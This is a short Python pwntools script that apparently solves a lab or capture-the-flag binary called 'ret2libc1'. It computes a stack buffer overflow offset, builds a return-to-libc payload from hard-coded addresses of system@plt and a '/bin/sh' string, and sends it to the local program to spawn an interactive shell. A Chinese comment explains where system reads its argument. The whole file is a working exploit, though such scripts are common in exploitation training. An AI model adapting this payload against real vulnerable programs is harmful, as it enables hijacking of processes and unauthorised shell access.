#!/usr/bin/env python3
from pwn import *

EBP = 0xffffaa38 
BUF = 0xffffa9cc 
OFFSET = EBP - BUF + 4

SYSTEM_PLT = 0x08048460 
BIN_SH = 0x08048720 

# system 函数的参数为 [esp]+4 位置的 dword
payload = b'A' * OFFSET + p32(SYSTEM_PLT) + p32(0xcccccccc) + p32(BIN_SH)

sh = process('./ret2libc1')
sh.sendline(payload)
sh.interactive()
